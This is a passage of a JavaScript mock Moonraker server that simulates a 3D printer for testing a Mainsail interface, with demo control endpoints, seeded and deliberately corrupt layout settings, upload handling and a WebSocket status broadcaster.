<text x="20" y="462" font-family="monospace" font-size="16" fill="#78909c">X ${x.toFixed(1)}  Y ${y.toFixed(1)}  ${new Date().toLocaleTimeString()}</text>
</svg>`
}

const controls = {
    print: (_name, params) =>
        startPrint(DEMO_FILE, { seconds: Number(params.get('seconds')), warmup: Number(params.get('warmup')) }),
    quickprint: () => startPrint(DEMO_FILE, { seconds: 90, warmup: 20 }),
    pause: pausePrint,
    resume: resumePrint,
    fail: failPrint,
    error: (name) => (name === undefined ? emergencyStop() : klipperError(name)),
    runout: filamentRunout,
    finish: () => endPrint('complete'),
    frame: timelapseFrame,
    idle: setIdle,
    reset: () => {
        resetStatus()
        lastSent = {}
        gcodeStore.length = 0
        setKlippyState('ready', 'Printer is ready')
        database = emptyDatabase()
        if (DB_FILE !== 'none') fs.writeFileSync(DB_FILE, JSON.stringify(database, null, 2))
    },
    reconnect: () => wss.clients.forEach((client) => client.close()),
    // a setting changed by another device: /demo/dbset?key=kiosk.actions.restart&value="pin"
    dbset: (_name, params) => dbSet('mainsail', params.get('key'), JSON.parse(params.get('value'))),
    classic: () => dbSet('mainsail', 'uiSettings.interfaceShell', 'classic'),
    helm: () => dbSet('mainsail', 'uiSettings.interfaceShell', 'helm'),
    spool: () =>
        dbSet('mainsail', 'spoolTracker', {
            enabled: true,
            name: 'Black PLA',
            material: 'PLA',
            sizeGrams: 1000,
            loadedAt: Date.now() / 1000 - SPOOL_LOADED_DAYS_AGO * DAY_SECONDS,
            usedLength: 0,
            lastJobId: historyJobs.find((entry) => entry.filename === 'tool_tray.gcode')?.job_id ?? null,
            baselineLength: 0,
        }),
    xss: injectXss,
    status: () => {},
}

const seedPresets = () => {
    database.mainsail ??= {}
    database.mainsail.presets ??= demoPresets()
}
seedPresets()
const resetWithoutPresets = controls.reset
controls.reset = () => {
    resetWithoutPresets()
    gcodeLog.length = 0
    rpcLog.length = 0
    uploadLog.length = 0
    seedPresets()
    seedHistory()
    announcements = null
    removeUploads()
}

// dashboard layouts: stored settings as other Mainsail versions and broken databases leave them
const layoutPanels = (visible, hidden = []) => [
    ...visible.map((name) => ({ name, visible: true })),
    ...hidden.map((name) => ({ name, visible: false })),
]
const dashboardLayoutSeeds = {
    legacy: () => ({
        desktopLayout1: layoutPanels(['temperature', 'macros'], ['machine-settings', 'miscellaneous']),
        desktopLayout2: layoutPanels(['print-hero', 'toolhead-control', 'extruder-control', 'webcam', 'miniconsole']),
        stateLayouts: {
            enabled: true,
            printing: {
                desktopLayout1: layoutPanels(['temperature'], ['macros', 'machine-settings', 'miscellaneous']),
                desktopLayout2: layoutPanels(
                    ['print-hero', 'miniconsole'],
                    ['webcam', 'toolhead-control', 'extruder-control']
                ),
            },
            error: {},
        },
    }),
    named: () => ({
        namedLayouts: {
            active: 'default',
            items: {
                default: { name: 'Everyday', order: 0 },
                calibration: {
                    name: 'Calibration',
                    order: 1,
                    snapshot: {
                        panels: {
                            desktopLayout1: layoutPanels(['toolhead-control', 'extruder-control']),
                            desktopLayout2: layoutPanels(['miniconsole', 'temperature']),
                            desktopLayout3: layoutPanels(
                                ['macros', 'machine-settings'],
                                ['print-hero', 'webcam', 'miscellaneous']
                            ),
                        },
                        columns: { desktop: { count: 3, widths: [7, 10, 7] } },
                        density: { miniconsole: 'expanded', temperature: 'compact', macros: 'compact' },
                    },
                },
                farm: {
                    name: 'Farm glance',
                    order: 2,
                    snapshot: {
                        panels: {
                            desktopLayout1: layoutPanels(['print-hero', 'webcam']),
                            desktopLayout2: layoutPanels(
                                ['temperature'],
                                [
                                    'toolhead-control',
                                    'extruder-control',
                                    'macros',
                                    'machine-settings',
                                    'miscellaneous',
                                    'miniconsole',
                                ]
                            ),
                        },
                        columns: { desktop: { count: 2, widths: [15, 9] } },
                        density: { 'print-hero': 'expanded' },
                    },
                },
            },
        },
    }),
    corrupt: () => ({
        desktopLayout1: layoutPanels(['macros']),
        desktopLayout2: layoutPanels(['temperature']),
        columns: { desktop: { count: 99, widths: 'wide' }, tablet: null },
        panelDensity: 'dense',
        namedLayouts: {
            active: 'gone',
            items: {
                first: { name: 'Kept', order: 0 },
                broken: { name: 'Broken', order: 1, snapshot: { panels: { desktopLayout1: 'nonsense' }, columns: 7 } },
                junk: 42,
            },
        },
    }),
}
controls.layouts = (name = 'named') => {
    if (!Object.hasOwn(dashboardLayoutSeeds, name)) throw new Error(`unknown layout example '${name}'`)

    database.mainsail ??= {}
    database.mainsail.dashboard = dashboardLayoutSeeds[name]()
    if (DB_FILE !== 'none') fs.writeFileSync(DB_FILE, JSON.stringify(database, null, 2))
}

const homeColumn = (mode, ...blocks) => ({ mode, blocks })
const homeLayoutSeeds = {
    named: () => ({
        active: 'default',
        items: {
            default: { name: 'Everyday', order: 0 },
            workshop: {
                name: 'Workshop',
                order: 1,
                layout: {
                    states: {
                        idle: [
                            homeColumn('split', 'ready'),
                            homeColumn('tabs', 'start', 'macros', 'console'),
                            homeColumn('split', 'camera', 'heat'),
                        ],
                        printing: [
                            homeColumn('split', 'job'),
                            homeColumn('tabs', 'console', 'camera', 'macros'),
                            homeColumn('split', 'heat', 'events'),
                        ],
                    },
                    actions: ['temperatures', 'speed', 'macros', 'console'],
                },
            },
            glance: {
                name: 'At a glance',
                order: 2,
                layout: {
                    states: {
                        idle: [
                            homeColumn('split', 'camera'),
                            homeColumn('split', 'start'),
                            homeColumn('split', 'heat', 'spool', 'last'),
                        ],
                        printing: [
                            homeColumn('split', 'job'),
                            homeColumn('split', 'camera'),
                            homeColumn('split', 'heat', 'spool'),
                        ],
                    },
                },
            },
        },
    }),
    corrupt: () => ({
        active: 'gone',
        showMenu: 'yes',
        items: {
            kept: { name: 'Kept', order: 0, layout: { states: { idle: 'nonsense', printing: [] }, actions: 7 } },
            tall: {
                name: 'Too tall',
                order: 1,
                layout: {
                    states: {
                        idle: [
                            homeColumn('split', 'start'),
                            homeColumn('split', 'ready', 'spool'),
                            homeColumn('split', 'camera', 'unknown-block'),
                        ],
                    },
                },
            },
            junk: 42,
        },
    }),
}
controls['home-layouts'] = (name = 'named') => {
    if (!Object.hasOwn(homeLayoutSeeds, name)) throw new Error(`unknown Home layout example '${name}'`)

    database.mainsail ??= {}
    database.mainsail.shellHome = homeLayoutSeeds[name]()
    if (DB_FILE !== 'none') fs.writeFileSync(DB_FILE, JSON.stringify(database, null, 2))
}

const configFileText = () =>
    Object.entries(fixture.status.configfile.config)
        .map(([name, options]) => {
            const lines = Object.entries(options).map(
                ([key, value]) => `${key}: ${String(value).replace(/\n/g, '\n  ')}`
            )
            return `[${name}]\n${lines.join('\n')}\n`
        })
        .join('\n')

const server = http.createServer((req, res) => {
    const url = new URL(req.url, `http://localhost:${PORT}`)
    const headers = {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Headers': '*',
        'Cache-Control': 'no-store',
    }

    if (url.pathname === '/demo/webcam.svg') {
        res.writeHead(200, { ...headers, 'Content-Type': 'image/svg+xml' })
        return res.end(webcamSvg())
    }

    const thumbnail = url.pathname.match(/^\/server\/files\/gcodes\/\.thumbs\/demo-(\d+)x\d+\.svg$/)
    if (thumbnail) {
        res.writeHead(200, { ...headers, 'Content-Type': 'image/svg+xml' })
        return res.end(thumbnailSvg(Number(thumbnail[1])))
    }

    if (url.pathname === '/server/database/list') {
        res.writeHead(200, { ...headers, 'Content-Type': 'application/json' })
        return res.end(JSON.stringify({ result: { namespaces: Object.keys(database), backups: [] } }))
    }

    if (url.pathname === '/server/database/item' && req.method === 'GET') {
        const namespace = url.searchParams.get('namespace')
        const key = url.searchParams.get('key')
        const value = dbGet(namespace, key)
        res.writeHead(value === undefined ? 404 : 200, { ...headers, 'Content-Type': 'application/json' })
        return res.end(
            JSON.stringify(value === undefined ? { error: { code: 404 } } : { result: { namespace, key, value } })
        )
    }

    if (url.pathname === '/demo/gcode-log') {
        res.writeHead(200, { ...headers, 'Content-Type': 'application/json' })
        return res.end(JSON.stringify(gcodeLog))
    }
    if (url.pathname === '/demo/rpc-log' || url.pathname === '/demo/upload-log') {
        res.writeHead(200, { ...headers, 'Content-Type': 'application/json' })
        return res.end(JSON.stringify(url.pathname === '/demo/rpc-log' ? rpcLog : uploadLog))
    }
    if (req.method === 'GET' && /^\/server\/files\/config\/[^.][^/]*\.(cfg|conf)$/.test(url.pathname)) {
        res.writeHead(200, { ...headers, 'Content-Type': 'text/plain' })
        return res.end(configFileText())
    }

    if (url.pathname === '/server/files/upload' && req.method === 'POST') {
        const chunks = []
        req.on('data', (chunk) => chunks.push(chunk))
        req.on('end', () => {
            const body = Buffer.concat(chunks)
            const filename = /filename="([^"]+)"/.exec(body.toString('latin1'))?.[1] ?? 'upload.gcode'
            const root = /name="root"\r\n\r\n([^\r]+)/.exec(body.toString('latin1'))?.[1] ?? 'gcodes'
            uploadLog.push({ root, filename })
            if (root !== 'gcodes') {
                res.writeHead(201, { ...headers, 'Content-Type': 'application/json' })
                return res.end(JSON.stringify({ item: { path: filename, root }, action: 'create_file' }))
            }
            const item = {
                path: filename,
                root: 'gcodes',
                modified: Date.now() / 1000,
                size: body.length,
                permissions: 'rw',
            }
            const directory = gcodesDirectory()
            directory.files = directory.files.filter((file) => file.filename !== filename)
            uploadedFiles.add(filename)
            directory.files.push({ modified: item.modified, size: item.size, permissions: 'rw', filename })
            broadcast('notify_filelist_changed', [{ action: 'create_file', item }])
            res.writeHead(201, { ...headers, 'Content-Type': 'application/json' })
            res.end(
                JSON.stringify({ result: { item, print_started: false, print_queued: false, action: 'create_file' } })
            )
        })
        return
    }

    const [command, argument] = url.pathname.replace('/demo/', '').split('/')
    const control = Object.hasOwn(controls, command) ? controls[command] : undefined
    if (url.pathname.startsWith('/demo/') && control) {
        try {
            control(argument, url.searchParams)
            res.writeHead(200, { ...headers, 'Content-Type': 'text/plain' })
            return res.end(`klipper: ${klippyState}  print: ${status.print_stats.state}\n`)
        } catch (error) {
            res.writeHead(409, { ...headers, 'Content-Type': 'text/plain' })
            return res.end(`${error.message}\n`)
        }
    }

    res.writeHead(req.method === 'OPTIONS' ? 204 : 404, headers)
    res.end()
})

const wss = new WebSocketServer({ server })

function broadcast(method, params) {
    const message = JSON.stringify({ jsonrpc: '2.0', method, params })
    wss.clients.forEach((client) => client.readyState === 1 && client.send(message))
}

wss.on('connection', (socket) => {
    socket.on('message', (data) => {
        let request
        try {
            request = JSON.parse(data.toString())
        } catch {
            return
        }

        const answer = (single) => {
            const response = { jsonrpc: '2.0', id: single.id }
            try {
                response.result = handleRpc(single)
            } catch (error) {
                response.error = { code: error.code ?? 400, message: error.message }
            }

            return response
        }
        if (Array.isArray(request)) return socket.send(JSON.stringify(request.map(answer)))

        const response = answer(request)
        if (request.id !== undefined) socket.send(JSON.stringify(response))
    })
})

const statusDiff = () => {
    const diff = {}
    for (const [name, object] of Object.entries(status)) {
        if (name === 'configfile') continue

        for (const [field, value] of Object.entries(object)) {
            const key = `${name}.${field}`
            const serialized = JSON.stringify(value)
            if (lastSent[key] === serialized) continue

            lastSent[key] = serialized
            ;(diff[name] ??= {})[field] = value
        }
    }

    return diff
}

statusDiff()
setInterval(() => {
    tick(0.5)
    const diff = statusDiff()
    if (Object.keys(diff).length) broadcast('notify_status_update', [clone(diff), eventtime()])
}, 500)

server.listen(PORT, () => console.log(`Mock Moonraker with simulated printer on http://localhost:${PORT}`))
